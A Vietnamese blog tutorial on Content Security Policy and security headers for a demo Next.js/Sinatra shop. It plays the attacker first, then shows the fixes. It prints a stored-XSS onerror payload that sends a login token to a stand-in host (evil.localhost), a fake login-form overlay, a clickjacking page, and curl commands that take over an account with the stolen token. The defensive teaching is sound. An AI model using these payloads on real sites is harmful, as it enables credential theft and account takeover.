---
layout: post
title:  "295. Content Security Policy (CSP) và các header bảo mật."
date:   2026-12-05 15:00:00 +0700
author: thach
categories: [Coding]
tags: [Web, Security]
image: assets/images/post_295/csp.png
---

Đọc định nghĩa CSP thì khá khô: "một header khai báo nguồn tài nguyên được phép tải". Bài này đi theo hướng khác. Ta dựng một shop nhỏ có lỗ hổng, đóng vai hacker khai thác nó bằng ba cách, rồi đổi vai sang developer để chặn từng cách một. Mọi ảnh chụp trong bài đều lấy từ demo chạy thật trên Chrome.

#### Hệ thống

- **Frontend**: Next.js 16 ở <mark>shop.localhost:3000</mark>. Mọi request <mark>/api/*</mark> được Next.js chuyển tiếp (rewrite) sang API.
- **Backend**: API viết bằng Sinatra ở <mark>localhost:4567</mark>: đăng nhập, xem và sửa tài khoản, đánh giá sản phẩm.
- **Hacker**: một server Sinatra khác ở <mark>evil.localhost:6660</mark>, có trang "Hacker console" liệt kê dữ liệu đánh cắp được.

![Trang sản phẩm của shop]({{ site.baseurl }}/assets/images/post_295/xss-review.jpg)

Có ba chỗ code trông rất bình thường. Thứ nhất, để khách in đậm, in nghiêng trong đánh giá, trang sản phẩm render nội dung dưới dạng HTML:

{% raw %}
```tsx
// app/page.tsx
{reviews.map((r, i) => (
  <div className="review" key={i}>
    <b className="author">{r.author}</b>
    {/* Cho phép khách dùng <b>, <i> trong đánh giá */}
    <div dangerouslySetInnerHTML={{ __html: r.body }} />
  </div>
))}
```
{% endraw %}

Thứ hai, API lưu nguyên văn những gì khách gửi lên:

```ruby
# api.rb
post "/products/1/reviews" do
  data = json_body
  REVIEWS << { author: data["author"].to_s, body: data["body"].to_s }
  status 201
  REVIEWS.last.to_json
end
```

Thứ ba, sau khi đăng nhập, token được cất trong <mark>localStorage</mark> và gửi kèm mỗi request qua header <mark>Authorization: Bearer ...</mark>. Rất nhiều app SPA làm đúng như vậy.

#### Vai hacker, đòn 1: đánh cắp token, chiếm tài khoản

**Dò lỗ hổng.** Hacker viết thử một đánh giá có <mark>&lt;b&gt;</mark> và thấy chữ được in đậm thật. Vậy là HTML do khách nhập được đưa thẳng vào trang. Tiếp theo là chọn payload. Thẻ <mark>&lt;script&gt;</mark> không chạy khi HTML được chèn bằng <mark>innerHTML</mark>, nên hacker dùng một mẹo chắc ăn hơn: ảnh lỗi kèm <mark>onerror</mark>. Ảnh <mark>src=x</mark> chắc chắn tải lỗi, và trình duyệt sẽ chạy đoạn JavaScript trong <mark>onerror</mark>.

**Gửi payload.** Không cần đăng nhập, chỉ cần gọi API như mọi khách khác:

```sh
curl -X POST http://shop.localhost:3000/api/products/1/reviews \
  -H 'Content-Type: application/json' -d @- <<'JSON'
{"author": "Minh Tuấn",
 "body": "Hàng chính hãng, rất đáng tiền! <img src=x hidden onerror=\"new Image().src='http://evil.localhost:6660/c?token='+localStorage.token\">"}
JSON
```

Phần dễ thấy là một lời khen. Phần ẩn đi (<mark>hidden</mark>) là ảnh lỗi: khi nó chạy, nó đọc token trong <mark>localStorage</mark> rồi gửi sang server hacker bằng cách tải một "ảnh" có token nằm trên URL.

**Chờ nạn nhân.** Người dùng An đăng nhập và mở trang sản phẩm. Họ chỉ thấy thêm một đánh giá tốt (ảnh ở đầu bài, đánh giá của "Minh Tuấn"). Cùng lúc đó, console của hacker nhận được token:

![Hacker console nhận được token]({{ site.baseurl }}/assets/images/post_295/xss-loot.jpg)

**Chiếm tài khoản.** Có token là có quyền của An. Hacker đổi email và mật khẩu, vì API không đòi nhập lại mật khẩu cũ:

```sh
TOKEN=5b0af86550abd04c811796834f76f495

curl http://shop.localhost:3000/api/me -H "Authorization: Bearer $TOKEN"
# {"name":"An","email":"an@shop.test"}

curl -X PATCH http://shop.localhost:3000/api/me -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"email":"hacker@evil.test","password":"da-bi-chiem"}'
# {"name":"An","email":"hacker@evil.test"}
```

An mở trang tài khoản và thấy email không còn là của mình. Lần đăng nhập sau, mật khẩu cũ cũng không dùng được nữa.

![Email tài khoản đã bị đổi]({{ site.baseurl }}/assets/images/post_295/takeover.jpg)

#### Đòn 2: không cần JavaScript, chỉ cần một form giả

Giả sử shop đã chặn được JavaScript. Hacker vẫn còn HTML. Lần này đánh giá chứa một lớp phủ toàn màn hình và một form đăng nhập, gửi về server của hacker:

```html
<div style="position:fixed;inset:0;background:rgba(0,0,0,.5);display:grid;place-items:center;z-index:9">
  <form action="http://evil.localhost:6660/phish" method="post" style="background:#fff;...">
    <h2>Phiên đăng nhập đã hết hạn</h2>
    <p>Vui lòng nhập lại mật khẩu để tiếp tục mua sắm.</p>
    <input name="email" value="an@shop.test">
    <input name="password" type="password" placeholder="Mật khẩu">
    <button>Đăng nhập</button>
  </form>
</div>
```

Popup này nằm trên đúng domain của shop, thanh địa chỉ vẫn là <mark>shop.localhost</mark>, nên rất khó nghi ngờ:

![Popup đăng nhập giả trên trang thật]({{ site.baseurl }}/assets/images/post_295/phishing.jpg)

An nhập mật khẩu, bấm "Đăng nhập", bị đưa về lại trang chủ như chưa có gì xảy ra. Mật khẩu đã nằm trong tay hacker:

![Hacker console nhận được mật khẩu]({{ site.baseurl }}/assets/images/post_295/phishing-loot.jpg)

#### Đòn 3: clickjacking

Đòn này không cần lỗ hổng nào trong code shop. Hacker dựng trang "Nhận voucher 500.000đ", nhúng trang tài khoản của shop vào một iframe gần như trong suốt (<mark>opacity: 0.0001</mark>), đặt sao cho nút "Xoá tài khoản" nằm đúng trên nút "Nhận voucher". Người dùng tưởng mình bấm nhận voucher, thật ra là bấm vào nút của shop. Ảnh dưới bật chế độ debug để thấy iframe:

![Trang voucher nhúng trang shop trong iframe]({{ site.baseurl }}/assets/images/post_295/clickjacking.jpg)

Trong demo này, iframe báo "Bạn chưa đăng nhập". Lý do là Chrome tách riêng <mark>localStorage</mark> của iframe khác site (storage partitioning), nên iframe không đọc được token. Nhưng nếu shop đăng nhập bằng cookie với <mark>SameSite=None</mark> (hay gặp ở app có SSO hoặc widget nhúng), iframe có thể ở trạng thái đã đăng nhập và cú bấm sẽ trúng nút "Xoá tài khoản" thật. Shop không nên trông vào việc trình duyệt tình cờ chặn giúp.

#### Vai developer, bước 1: sửa tận gốc

Lỗi gốc là API lưu HTML tuỳ ý và frontend in ra nguyên văn. Nếu không thật sự cần HTML, cách đúng nhất là render dạng text: <mark>&lt;div&gt;{r.body}&lt;/div&gt;</mark>, React sẽ tự escape. Còn nếu muốn giữ <mark>&lt;b&gt;</mark>, <mark>&lt;i&gt;</mark>, hãy lọc HTML theo danh sách thẻ được phép, ví dụ bằng gem [sanitize](https://github.com/rgrove/sanitize):

```ruby
require "sanitize"

post "/products/1/reviews" do
  data = json_body
  body = Sanitize.fragment(data["body"].to_s, elements: %w[b i])  # chỉ giữ <b>, <i>
  REVIEWS << { author: data["author"].to_s, body: body }
  # ...
end
```

Chạy thử với cả hai payload, chỉ còn lại chữ:

```
vào:  Hàng chính hãng, <b>rất</b> đáng tiền! <img src=x hidden onerror="alert(1)"><div style="position:fixed"><form action="http://evil"><h2>Phiên hết hạn</h2><input name=password></form></div>
ra:   Hàng chính hãng, <b>rất</b> đáng tiền!   Phiên hết hạn
```

Dữ liệu đã lưu từ trước vẫn còn payload, nên cần lọc lại cả dữ liệu cũ, hoặc lọc ở chỗ render.

#### Bước 2: thêm CSP, để lần sau quên lọc cũng không sao

Sửa một chỗ chưa đủ. Sáu tháng sau, một người khác thêm <mark>dangerouslySetInnerHTML</mark> để hiển thị mô tả sản phẩm, hoặc một thư viện render Markdown có lỗi. **Content Security Policy (CSP)** là lớp phòng thủ thứ hai: server gửi header nói cho trình duyệt biết trang này được chạy script nào, tải ảnh từ đâu, gửi form tới đâu, ai được nhúng trang. Mọi thứ khác bị trình duyệt chặn, kể cả khi HTML đã bị chèn mã độc.

Trong Next.js 16, CSP được đặt trong <mark>proxy.ts</mark> (tên mới của <mark>middleware.ts</mark>):

```ts
// proxy.ts
import { NextRequest, NextResponse } from "next/server";

export function proxy(request: NextRequest) {
  // Mỗi request một nonce mới, hacker không thể đoán trước
  const nonce = Buffer.from(crypto.randomUUID()).toString("base64");
  const csp = [
    "default-src 'self'",
    `script-src 'nonce-${nonce}' 'strict-dynamic'`,
    `style-src 'self' 'nonce-${nonce}'`,
    "img-src 'self'",
    "connect-src 'self'",
    "form-action 'self'",
    "frame-ancestors 'none'",
    "object-src 'none'",
    "base-uri 'none'",
    "report-uri /api/csp-reports",
  ].join("; ");

  // Gắn CSP vào request để Next.js đọc ra nonce và gắn cho script của nó
  const requestHeaders = new Headers(request.headers);
  requestHeaders.set("x-nonce", nonce);
  requestHeaders.set("Content-Security-Policy", csp);

  const response = NextResponse.next({ request: { headers: requestHeaders } });
  response.headers.set("Content-Security-Policy", csp);
  return response;
}

export const config = {
  // Bỏ qua /api (Sinatra tự lo header), file tĩnh và prefetch
  matcher: [
    {
      source: "/((?!api|_next/static|_next/image|favicon.ico).*)",
      missing: [
        { type: "header", key: "next-router-prefetch" },
        { type: "header", key: "purpose", value: "prefetch" },
      ],
    },
  ],
};
```

Mỗi dòng trong policy chặn một việc hacker đã làm:

| Directive | Ý nghĩa | Chặn đòn nào |
|---|---|---|
| <mark>script-src 'nonce-…' 'strict-dynamic'</mark> | Chỉ chạy script có đúng nonce của lần tải này, và script do chúng nạp thêm. Thuộc tính <mark>onerror</mark>, <mark>onclick</mark> không bao giờ có nonce nên luôn bị chặn | Đòn 1 |
| <mark>img-src 'self'</mark>, <mark>connect-src 'self'</mark> | Chỉ tải ảnh, gọi <mark>fetch</mark> tới chính shop. Lỡ có script lọt qua cũng khó gửi dữ liệu ra ngoài | Đòn 1 |
| <mark>style-src 'self' 'nonce-…'</mark> | Thuộc tính <mark>style="..."</mark> bị chèn không có tác dụng, nên không dựng được lớp phủ | Đòn 2 |
| <mark>form-action 'self'</mark> | Form chỉ được gửi về chính shop | Đòn 2 |
| <mark>frame-ancestors 'none'</mark> | Không site nào được nhúng shop vào iframe | Đòn 3 |
| <mark>object-src 'none'</mark>, <mark>base-uri 'none'</mark> | Chặn plugin, và chặn thẻ <mark>&lt;base&gt;</mark> đổi đích của mọi URL tương đối | Các biến thể khác |
| <mark>report-uri</mark> | Trình duyệt gửi báo cáo mỗi lần chặn | Để developer biết đang bị tấn công |

Lưu ý: <mark>form-action</mark> và <mark>frame-ancestors</mark> **không** lấy giá trị từ <mark>default-src</mark>, không khai báo là không có tác dụng.

**Nonce hoạt động thế nào?** Mỗi request, proxy sinh một chuỗi ngẫu nhiên và đưa vào header. Next.js đọc header đó và tự gắn nonce cho mọi thẻ script của nó:

```html
<script src="/_next/static/chunks/3f59deov-4q1z.js" async="" nonce="MTJiOTA3YjctYzkyMi00MmYxLWJkOGMtZTVlNGE4MDBiYTNi">
```

Hacker viết payload từ trước, không thể biết nonce của lần tải trang sau, nên script của họ không chạy. Còn <mark>'strict-dynamic'</mark> cho phép script đã có nonce nạp thêm script khác, để các chunk của Next.js, Google Tag Manager hay Stripe.js vẫn hoạt động mà không cần liệt kê domain.

Ba điểm cần biết khi làm với Next.js:

- **Trang phải render theo từng request.** Trang tĩnh được build sẵn, lúc đó chưa có nonce, nên script của nó sẽ bị chặn. Gọi <mark>await connection()</mark> (từ <mark>next/server</mark>) trong layout gốc để mọi trang thành động. Hệ quả là mất cache trang tĩnh, và không dùng được Partial Prerendering (<mark>cacheComponents</mark>).
- **Chế độ dev cần thêm <mark>'unsafe-eval'</mark>** vì React dùng <mark>eval</mark> để hiện lỗi chi tiết. Bản production (<mark>next build && next start</mark>) thì không cần.
- **<mark>style={...}</mark> trong JSX** khi render phía server thành thuộc tính <mark>style</mark> và bị chặn. Chuyển sang class CSS.

API Sinatra nhận báo cáo vi phạm. Vì <mark>/api/*</mark> được rewrite sang Sinatra, đường dẫn <mark>/api/csp-reports</mark> cùng origin với shop:

```ruby
# Trình duyệt gửi báo cáo vi phạm CSP về đây
post "/csp-reports" do
  report = JSON.parse(request.body.read)["csp-report"] rescue {}
  warn "[CSP] chặn #{report["effective-directive"]}: #{report["blocked-uri"]} (trang #{report["document-uri"]})"
  status 204
end
```

Endpoint này ai cũng gọi được, nên ở production nhớ giới hạn tốc độ và kích thước request, hoặc gửi báo cáo tới dịch vụ như Sentry.

#### Hacker thử lại

**Đòn 1.** Đánh giá độc vẫn nằm trong database, trang vẫn hiển thị y như trước. Nhưng console của hacker trống trơn:

![Hacker console không nhận được gì]({{ site.baseurl }}/assets/images/post_295/csp-loot-empty.jpg)

DevTools của An ghi lại lý do:

```
Executing inline event handler violates the following Content Security Policy directive
'script-src 'nonce-Mzc5YTZkZDgtNTY4ZC00ODY0LWI0MDYtZWNjNjYzMzFjYjVk' 'strict-dynamic''.
... The action has been blocked.
```

**Đòn 2.** Thuộc tính <mark>style</mark> bị chặn nên không còn lớp phủ, form giả lộ nguyên hình là một đoạn HTML lạc lõng trong phần đánh giá. Nếu ai đó vẫn nhập mật khẩu và bấm gửi, trang đứng yên, không có request nào tới server hacker:

![Form giả không còn lớp phủ, gửi bị chặn]({{ site.baseurl }}/assets/images/post_295/csp-phishing-blocked.jpg)

```
Sending form data to 'http://evil.localhost:6660/phish' violates the following
Content Security Policy directive: "form-action 'self'". The request has been blocked.
```

**Đòn 3.** Iframe không tải được trang shop, chỉ còn lại nút "Nhận voucher" của chính hacker, bấm vào chẳng có gì xảy ra:

![Trang voucher không nhúng được shop]({{ site.baseurl }}/assets/images/post_295/csp-clickjacking-blocked.jpg)

```
Framing 'http://shop.localhost:3000/' violates the following Content Security Policy
directive: "frame-ancestors 'none'". The request has been blocked.
```

Còn developer thì thấy ngay trong log của API là có người đang thử tấn công, và tấn công ở trang nào:

```
[CSP] chặn script-src-attr: inline (trang http://shop.localhost:3000/)
[CSP] chặn style-src-attr: inline (trang http://shop.localhost:3000/)
```

#### Bước 3: giảm thiệt hại nếu vẫn bị lọt

CSP là lớp thứ hai, không phải lớp cuối. Thêm vài thay đổi để lần sau dù có lỗ hổng, hacker cũng lấy được ít hơn:

- **Đừng để token trong <mark>localStorage</mark>.** Mọi script chạy trên trang đều đọc được nó. Đặt token vào cookie <mark>HttpOnly; Secure; SameSite=Lax</mark>: JavaScript không đọc được, trình duyệt tự gửi kèm request.
- **Thao tác nhạy cảm phải xác nhận lại.** Đổi email, đổi mật khẩu, xoá tài khoản nên đòi mật khẩu hiện tại hoặc mã OTP. Khi đó token bị lộ cũng không đủ để chiếm tài khoản.
- **API cũng gửi header bảo mật.** API chỉ trả JSON nên có thể khoá chặt nhất. Sinatra (qua rack-protection) đã gửi sẵn <mark>X-Content-Type-Options: nosniff</mark>, chỉ cần thêm:

```ruby
before do
  content_type :json
  # API chỉ trả JSON: không cho tải gì, không cho nhúng
  headers "Content-Security-Policy" => "default-src 'none'; frame-ancestors 'none'",
          "Referrer-Policy" => "no-referrer"
end
```

#### Bật CSP cho app đang chạy: Report-Only trước

Bật một CSP chặt lên app thật mà không thử trước gần như chắc chắn làm hỏng gì đó: một nút dùng <mark>onclick</mark>, một widget chat, một thuộc tính <mark>style</mark>. Cách an toàn:

1. Gửi policy qua header <mark>Content-Security-Policy-Report-Only</mark>. Trình duyệt **không chặn gì**, chỉ gửi báo cáo những gì lẽ ra bị chặn.
2. Đọc báo cáo vài ngày, sửa từng chỗ: <mark>onclick</mark> thành <mark>addEventListener</mark>, <mark>style="..."</mark> thành class, script bên thứ ba thì gắn nonce.
3. Khi báo cáo chỉ còn nhiễu (do extension của trình duyệt, bot), đổi sang <mark>Content-Security-Policy</mark>.

<mark>report-uri</mark> đã bị đánh dấu deprecated nhưng vẫn được hỗ trợ rộng nhất. Cơ chế mới là <mark>report-to</mark> đi kèm header <mark>Reporting-Endpoints</mark>; trình duyệt gom báo cáo rồi gửi theo lô nên có thể đến trễ. Khai báo cả hai cũng được: trình duyệt hiểu <mark>report-to</mark> sẽ bỏ qua <mark>report-uri</mark>.

Trang tĩnh không sinh được nonce (như GitHub Pages của blog này) thì dùng hash của nội dung script, <mark>'sha256-…'</mark>, thay cho nonce. Khi một script inline bị chặn, Chrome in luôn hash đúng trong thông báo lỗi ở Console.

#### Các header bảo mật khác

CSP là header quan trọng nhất, nhưng nên gửi kèm:

| Header | Chống gì | Giá trị nên dùng |
|---|---|---|
| <mark>Strict-Transport-Security</mark> (HSTS) | Bị hạ xuống HTTP, nghe lén trên Wi-Fi công cộng | <mark>max-age=63072000; includeSubDomains</mark> |
| <mark>X-Frame-Options</mark> | Clickjacking, cho trình duyệt cũ không hiểu <mark>frame-ancestors</mark> | <mark>DENY</mark> |
| <mark>X-Content-Type-Options</mark> | Trình duyệt "đoán" file text là HTML/JS rồi chạy | <mark>nosniff</mark> |
| <mark>Referrer-Policy</mark> | Lộ URL đầy đủ (token, ID trong query) sang site khác | <mark>strict-origin-when-cross-origin</mark> |
| <mark>Permissions-Policy</mark> | Script hoặc iframe dùng camera, micro, vị trí | <mark>camera=(), microphone=(), geolocation=()</mark> |
| <mark>Cross-Origin-Opener-Policy</mark> | Cửa sổ do site khác mở điều khiển trang qua <mark>window.opener</mark> | <mark>same-origin</mark> |
| <mark>X-XSS-Protection</mark> | Đã lỗi thời, có thể tự tạo ra lỗ hổng | <mark>0</mark> hoặc không gửi |

Trong Next.js, các header cố định này đặt trong <mark>headers()</mark> của <mark>next.config.ts</mark>. Riêng CSP có nonce thì phải nằm trong <mark>proxy.ts</mark> vì đổi theo từng request. HSTS chỉ bật khi HTTPS đã chạy ổn trên mọi subdomain, vì trình duyệt sẽ nhớ và từ chối HTTP trong suốt <mark>max-age</mark>.

Kiểm tra nhanh header thực tế:

```sh
curl -sI https://example.com | grep -iE "^(content-security|strict-transport|x-frame|x-content|referrer|permissions)"
```

[CSP Evaluator](https://csp-evaluator.withgoogle.com/) của Google chấm điểm policy và chỉ ra chỗ có thể bị vượt qua. Nên viết thêm test để header không bị mất sau một lần refactor, như trong bài [Kiểm thử bảo mật cho app của chính mình]({{ site.baseurl }}/system-testing-part-4/).

#### Tóm tắt

1. Hacker chỉ cần một chỗ in HTML của người dùng ra trang là đánh cắp được token, dựng được form giả. Sửa gốc: render dạng text, hoặc lọc HTML theo danh sách thẻ cho phép.
2. CSP là lớp thứ hai cho lần sau ai đó quên lọc: <mark>script-src 'nonce-…' 'strict-dynamic'</mark> chặn script bị chèn, <mark>form-action</mark> chặn form giả, <mark>frame-ancestors</mark> chặn clickjacking.
3. Với Next.js: đặt CSP trong <mark>proxy.ts</mark>, nonce mới cho mỗi request, trang phải render động.
4. Giảm thiệt hại: token trong cookie <mark>HttpOnly</mark>, đòi xác nhận lại khi đổi email, mật khẩu.
5. Bật Report-Only trước, đọc báo cáo, rồi mới chặn thật.

Tham khảo: [MDN: Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP), [Next.js: Content Security Policy](https://nextjs.org/docs/app/guides/content-security-policy), [MDN: Clickjacking](https://developer.mozilla.org/en-US/docs/Web/Security/Attacks/Clickjacking), [OWASP: XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html).
